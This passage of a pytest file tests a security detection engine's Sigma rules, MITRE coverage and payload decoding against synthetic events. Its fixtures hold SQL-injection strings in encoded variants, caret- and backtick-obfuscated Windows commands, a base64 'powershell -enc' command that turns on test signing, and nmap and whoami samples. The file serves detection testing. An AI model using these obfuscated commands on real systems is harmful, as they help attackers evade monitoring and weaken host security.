    assert all(summary[key] > 0 for key in ("runnable_default", "runnable_lab", "runnable_linux"))
    assert all(summary[key] <= summary["total"] for key in ("runnable_default", "runnable_lab", "runnable_linux"))
    rules = {rule["rule_id"]: rule for rule in report["rules"]}
    assert "linux" in rules[1001]["runnable_profiles"]
    assert "linux" not in rules[4001]["runnable_profiles"]
    assert "linux" in rules[6001]["runnable_profiles"]
    assert "linux" in rules[6002]["runnable_profiles"]
    assert "linux" in rules[6003]["runnable_profiles"]
    assert all(
        "linux" in rules[rule_id]["runnable_profiles"]
        for rule_id in range(6004, 6024)
    )
    assert all(not rules[rule_id]["missing_fields"] for rule_id in (6001, 6002, 6003))
    assert not any(
        "6001_" in error or "6002_" in error or "6003_" in error
        for error in report["errors"]
    )
    assert rules[4001]["cannot_run_reason"] is not None
    assert all(
        "ndr" in rules[rule_id]["runnable_profiles"]
        for rule_id in (
            5857, 5858, 5859, 5860, 5861, 5862, 5863, 5864,
            5865, 5866, 5869, 5877, 5889, 5909, 5910, 5911,
            5912, 5913, 5921, 5212,
        )
    )
    assert all(
        "cloud" in rules[rule_id]["runnable_profiles"]
        for rule_id in (*range(5902, 5909), 5914, *range(5915, 5921))
    )
    assert all(
        "yara" in rules[rule_id]["runnable_profiles"]
        for rule_id in range(5922, 5927)
    )
    assert "windows_etw" in rules[5930]["runnable_profiles"]
    assert all(
        "windows_etw" in rules[rule_id]["runnable_profiles"]
        for rule_id in (5931, 5932)
    )
    assert "threat_intel" in rules[9301]["runnable_profiles"]


def test_covered_cross_platform_techniques_include_linux_telemetry():
    from app.services.mitre_coverage import get_mitre_coverage

    coverage = get_mitre_coverage(profile_name="linux")
    techniques = {item["id"]: item for item in coverage["techniques"]}
    linux_techniques = {
        "T1018",
        "T1046",
        "T1053.006",
        "T1059",
        "T1059.001",
        "T1059.007",
        "T1069.002",
        "T1078",
        "T1087",
        "T1098",
        "T1110.001",
        "T1110.002",
        "T1110.003",
        "T1110.004",
        "T1136.001",
        "T1204.002",
        "T1489",
        "T1490",
        "T1547.013",
        "T1558.003",
        "T1558.004",
        "T1003.007",
        "T1070.002",
        "T1555.005",
        "T1562.001",
        "T1569.002",
    }

    for technique_id in linux_techniques:
        assert any(
            item["configured"]
            and item["channel"] in {"linux-auth", "linux-auditd"}
            for item in techniques[technique_id]["telemetry"]
        ), technique_id


_PHASE3_RULES = sorted(
    (rule for rule in load_sigma_rules() if rule["id"] >= 5000),
    key=lambda rule: rule["id"],
)
# Both had the same logic as rule 5766.
REPLACED_RULES = {5817, 5834}
_PHASE3_RULE_IDS = [rule["id"] for rule in _PHASE3_RULES]
_PHASE3_RULE_TEST_IDS = [
    f"{rule['id']}-{rule['metadata']['title'].lower().replace(' ', '-')}"
    for rule in _PHASE3_RULES
]


@pytest.mark.parametrize(
    ("payload", "expected"),
    [
        ("admin%27%20--", "admin' --"),
        ("admin&#39; --", "admin' --"),
        (r"admin\u0027 --", "admin' --"),
        ("YWRtaW4nIC0t", "admin' --"),
        ("payload=YWRtaW4nIC0t", "admin' --"),
        ("61646d696e27202d2d", "admin' --"),
        ("q=61646d696e27202d2d", "admin' --"),
    ],
)
def test_web_request_decoded_variants_include_obfuscated_payloads(payload, expected):
    assert expected in _decoded_variants(payload)


@pytest.mark.parametrize("rule_id", _PHASE3_RULE_IDS, ids=_PHASE3_RULE_TEST_IDS)
def test_phase3_sigma_rules_match_positive_and_reject_negative_events(
    rule_id, phase3_rule_fixtures, phase3_sigma_rules
):
    fixture_catalog = phase3_rule_fixtures
    rules_by_id = phase3_sigma_rules
    rule = rules_by_id[rule_id]
    event_references = rule["metadata"]["test_events"]

    # Stable rules run in production, so each needs the checks in that file.
    if rule_id in APPROVED_RULES:
        expected_statuses = {"stable"}
    elif rule_id in REPLACED_RULES:
        expected_statuses = {"deprecated"}
    else:
        expected_statuses = {"experimental", "testing"}
    assert rule["metadata"]["status"] in expected_statuses
    assert rule["metadata"]["known_evasions"]
    assert rule["metadata"]["confidence_rationale"]
    for polarity, expected in (("positive", True), ("negative", False)):
        record = fixture_catalog[event_references[polarity]]
        normalized = normalize_event(record)
        event = Batch(
            agent_id="phase3-fixture",
            hostname="phase3-lab",
            events=[normalized],
        ).events[0]
        assert event.synthetic is True
        assert rule["matcher"](event) is expected


def test_t1033_rule_matches_whoami_atomic_behavior(phase3_rule_fixtures, phase3_sigma_rules):
    rule = phase3_sigma_rules[5604]
    event = Batch(
        agent_id="phase3-fixture",
        hostname="phase3-lab",
        events=[normalize_event(phase3_rule_fixtures["phase3.5604.whoami_positive"])],
    ).events[0]

    assert event.synthetic is True
    assert rule["matcher"](event) is True


def test_windows_password_spray_requires_five_distinct_accounts(monkeypatch):
    for _ in range(5):
        _, saved = _analyze(
            monkeypatch,
            {
                "EventID": 4625,
                "Channel": "Security",
                "timestamp": 1_800_000_000,
                "EventData": {
                    "LogonType": "3",
                    "IpAddress": "203.0.113.80",
                    "TargetUserName": "same-user",
                },
                "Message": "Synthetic failed network logon.",
            },
        )
        assert all(alert[3] != 5148 for alert in saved)

    for index in range(5):
        _, saved = _analyze(
            monkeypatch,
            {
                "EventID": 4625,
                "Channel": "Security",
                "timestamp": 1_800_000_010 + index,
                "EventData": {
                    "LogonType": "3",
                    "IpAddress": "203.0.113.81",
                    "TargetUserName": f"account-{index}",
                },
                "Message": "Synthetic failed network logon.",
            },
        )
        spray_alerts = [alert for alert in saved if alert[3] == 5148]
        assert bool(spray_alerts) is (index == 4)
def test_linux_account_audit_rules_reject_auth_journal_channel():
    event = Batch(
        agent_id="phase3-fixture",
        hostname="phase3-lab",
        events=[
            normalize_event(
                {
                    "source": "log",
                    "platform": "linux",
                    "channel": "linux-auth",
                    "log": 'type=ADD_USER msg=audit(1800000000.001:100): op=adding user acct="lab-user"',
                    "synthetic": True,
                    "timestamp": 1_800_000_000,
                }
            )
        ],
    ).events[0]
    rules = {rule["id"]: rule for rule in load_sigma_rules()}

    assert rules[6001]["matcher"](event) is False
    assert rules[6002]["matcher"](event) is False
    assert rules[6003]["matcher"](event) is False


def test_linux_process_audit_rules_reject_auth_journal_channel():
    event = Batch(
        agent_id="phase3-fixture",
        hostname="phase3-lab",
        events=[
            normalize_event(
                {
                    "source": "log",
                    "platform": "linux",
                    "channel": "linux-auth",
                    "log": 'sshd[1234]: Accepted publickey for lab-user from 192.0.2.10 port 22 ssh2',
                    "synthetic": True,
                    "timestamp": 1_800_000_000,
                }
            )
        ],
    ).events[0]
    rules = {rule["id"]: rule for rule in load_sigma_rules()}

    assert all(rules[rule_id]["matcher"](event) is False for rule_id in range(6004, 6016))
    assert rules[6017]["matcher"](event) is False
    assert rules[6018]["matcher"](event) is False
    assert rules[6019]["matcher"](event) is False
    assert rules[6020]["matcher"](event) is False
    assert rules[6021]["matcher"](event) is False
    assert rules[6022]["matcher"](event) is False
    assert rules[6023]["matcher"](event) is False


def test_linux_remote_system_discovery_ignores_routine_local_interface_queries():
    rule = next(rule for rule in load_sigma_rules() if rule["id"] == 6006)

    def matches(log):
        event = Batch(
            agent_id="phase3-fixture",
            hostname="phase3-lab",
            events=[
                normalize_event({
                    "source": "log",
                    "platform": "linux",
                    "channel": "linux-auditd",
                    "log": log,
                    "synthetic": True,
                    "timestamp": 1_800_000_000,
                })
            ],
        ).events[0]
        return rule["matcher"](event)

    assert matches('type=EXECVE msg=audit(1800000000.001:1): argc=3 a0="ip" a1="neigh" a2="show"')
    assert matches('type=EXECVE msg=audit(1800000000.001:2): argc=2 a0="nmap" a1="192.0.2.10"')
    assert not matches('type=EXECVE msg=audit(1800000000.001:3): argc=3 a0="ip" a1="addr" a2="show"')
    assert not matches('type=EXECVE msg=audit(1800000000.001:4): argc=3 a0="ip" a1="tuntap" a2="show"')


@pytest.fixture(scope="module")
def phase3_rule_fixtures():
    from ruamel.yaml import YAML

    fixture_dir = Path(__file__).parent / "fixtures"
    yaml = YAML(typ="safe")
    phase3 = yaml.load(fixture_dir / "phase3_events.yml")["events"]
    collection = yaml.load(fixture_dir / "collection_events.yml")["events"]
    return {**phase3, **collection}


@pytest.fixture(scope="module")
def phase3_sigma_rules():
    return {rule["id"]: rule for rule in load_sigma_rules()}


def test_command_normalization_catches_evasion_variants_and_preserves_raw(phase3_sigma_rules):
    import base64

    def _make_event(record: dict):
        return Batch(
            agent_id="phase3-fixture",
            hostname="phase3-lab",
            events=[normalize_event(record)],
        ).events[0]

    caret_raw = "bcdedit.exe  /set  test^sign^ing  on"
    caret_event = _make_event(
        {
            "synthetic": True,
            "timestamp": 1800000000,
            "Channel": "Security",
            "EventID": "4688",
            "EventData": {
                "Image": r"C:\Windows\System32\bcdedit.exe",
                "CommandLine": caret_raw,
            },
            "Message": "Sanitized synthetic Windows event.",
        }
    )
    assert phase3_sigma_rules[5749]["matcher"](caret_event) is True
    assert caret_event.command_line == caret_raw

    backtick_raw = r"Unb`lock-Fi`le -Path C:\Users\Public\payload.ps1"
    backtick_event = _make_event(
        {
            "synthetic": True,
            "timestamp": 1800000000,
            "Channel": "Microsoft-Windows-PowerShell/Operational",
            "EventID": "4104",
            "EventData": {"ScriptBlockText": backtick_raw},
            "Message": "Sanitized synthetic Windows event.",
        }
    )
    assert phase3_sigma_rules[5752]["matcher"](backtick_event) is True
    assert backtick_event.fields["ScriptBlockText"] == backtick_raw

    encoded_payload = base64.b64encode(
        "bcdedit.exe /set testsigning on".encode("utf-16-le")
    ).decode("ascii")
    enc_event = _make_event(
        {
            "synthetic": True,
            "timestamp": 1800000000,
            "Channel": "Security",
            "EventID": "4688",
            "EventData": {
                "Image": r"C:\Windows\System32\bcdedit.exe",
                "CommandLine": f"powershell.exe -NoP -enc {encoded_payload}",
            },
            "Message": "Sanitized synthetic Windows event.",
        }
    )
    assert phase3_sigma_rules[5749]["matcher"](enc_event) is True

    malformed_event = _make_event(
        {
            "synthetic": True,
            "timestamp": 1800000000,
            "Channel": "Security",
            "EventID": "4688",
            "EventData": {
                "Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                "CommandLine": "powershell.exe -enc NOT_VALID_BASE64!!!",
            },
            "Message": "Sanitized synthetic Windows event.",
        }
    )
    assert phase3_sigma_rules[5752]["matcher"](malformed_event) is False

    renamed_potato_event = _make_event(
        {
            "synthetic": True,
            "timestamp": 1800000000,
            "Channel": "Microsoft-Windows-Sysmon/Operational",
            "EventID": "1",
            "EventData": {
                "ParentImage": r"C:\Windows\System32\inetsrv\w3wp.exe",
                "Image": r"C:\Windows\System32\cmd.exe",
                "CommandLine": "cmd.exe /c whoami",
                "User": r"NT AUTHORITY\SYSTEM",
            },
            "Message": "Sanitized synthetic Windows event.",
        }
    )
    assert phase3_sigma_rules[5756]["matcher"](renamed_potato_event) is True
